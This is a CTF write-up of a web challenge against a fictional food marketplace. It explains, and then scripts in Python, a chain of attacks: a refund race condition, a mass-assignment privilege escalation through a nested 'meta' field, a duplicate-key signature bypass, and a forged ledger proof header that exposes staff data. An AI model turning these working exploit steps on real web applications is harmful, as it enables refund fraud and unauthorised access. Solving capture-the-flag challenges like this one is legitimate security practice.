# BYPASS CTF 2026-27 Quals - [Web] Lumora Marketplace

| Category | Points | Solved |
|---|---|---|
| Web | 200 | 2026-12-27 04:14 KST |

### Description

> **Lumora Marketplace** is our shiny new storefront for authentic Indian food — customers, verified sellers, store credit, the works. Security swears it's locked down.
>
> You have a fresh customer account. The platform's internal ledger is *staff only*. Work your way up.
>
> *Flag format: BYPASS_CTF{...}. Everything you need is reachable from a normal browser session.*

<br>

### Analysis

After signing up, the store credit was $0 and there was one $200 order that could be refunded.

Applying as a seller needs a $750 deposit.

Refunding the same order twice is blocked with `already refunded`, but when I sent 5 requests at the same time, they all went through because of a race condition and I had $1000.

But even with $1000, applying did not make me a seller.

```json
{"ok":false,"error":"application received; account is not yet an activated seller"}
```

I opened `/js/seller.js` and a comment stood out.

```js
// The storefront submits exactly what the form collects: a plain profile.
var payload = { store: fd.get("store") || "", profile: { description: fd.get("description") || "" } };
```

It looked like adding a field that is not in the form might work. I added `caps`, which looked like the permissions, and it was blocked with `field not allowed: caps`.

I also tried putting it inside `profile` and using `__proto__`, but the response stayed the same.

I made top-level objects with various names and put `caps` inside them, and the response changed with `meta`.

```
{"store":"Home Kitchen","profile":{"description":"home food"},"caps":["seller"]}
-> {"ok":false,"error":"field not allowed: caps"}

{"store":"Home Kitchen","profile":{"description":"home food"},"meta":{"caps":["seller"]}}
-> {"ok":true,"storeId":12,"wallet":250}
```

The filter seems to look only at the top-level fields, and the values inside `meta` seem to be merged into the account as they are.

<br>

### Exploit

The seller page has a feature that changes prices with a signed manifest, and it says the signature is verified over the canonical form of the manifest.

The signature still passed when I removed whitespace or changed the field order, and adding an unknown field gave `manifest signature invalid`.

What happens if `store` is written twice? Inserting `0` in front broke the signature, but putting it at the very end passed.

![The manifest with store written twice](img/01_bulk.png)

The signature is verified with the first `store`, and the update is applied with the last `store`. `0` is the platform store, so I even got staff permission.

Now I had to find the ledger. Opening `/api/internal/ledger` said `open the ledger console first`.

The console was at `/internal`, and `/js/ledger.js` computes a proof and sends it in the `x-ledger-proof` header.

The formula is right there in the file, so I moved the whole process into a script.

```python
import requests,re,json,html,hashlib,secrets
from concurrent.futures import ThreadPoolExecutor
U='http://<server>:8800'; s=requests.Session()
s.post(U+'/signup',data={'email':f'cust{secrets.token_hex(4)}@example.com','password':secrets.token_urlsafe(12)})
oid=re.search(r'data-order="([^"]+)"',s.get(U+'/account').text)[1]

# 1. refund the same order 5 times at once (connections must be opened first for the requests to overlap)
with ThreadPoolExecutor(5) as ex:
    list(ex.map(lambda _:s.get(U+'/account').status_code,range(5)))
    list(ex.map(lambda _:s.post(U+'/api/refund',json={'orderId':oid}).json(),range(5)))

# 2. seller permission through caps inside meta
s.post(U+'/api/seller/apply',json={'store':'Home Kitchen','profile':{'description':'home food'},'meta':{'caps':['seller']}})

# 3. the signature uses the first store, the update uses the last store
t=s.get(U+'/seller').text
m=html.unescape(re.search(r'id="manifest"[^>]*>(.*?)</textarea>',t,re.S)[1]).rstrip()
sig=re.search(r'id="sig"[^>]*value="([^"]+)"',t)[1]
s.post(U+'/api/seller/bulk',json={'manifest':m[:-1]+',"store":0}','sig':sig})

# 4. same calculation as ledger.js
t=s.get(U+'/internal').text
ch=re.search(r'__LCHAL__="([^"]+)"',t)[1]
caps=json.loads(re.search(r'__CAPS__=(\[.*?\])',t)[1])
proof=hashlib.sha256(f"{ch[::-1]}|{','.join(sorted(caps))}|lumora-ledger-v1".encode()).hexdigest()
print(s.get(U+'/api/internal/ledger',headers={'x-ledger-proof':proof}).json()['rows'][-1])
```

![The staff ledger](img/02_ledger.png)

flag is

***BYPASS_CTF{lum0r4_ea96c0afcb82334372}***
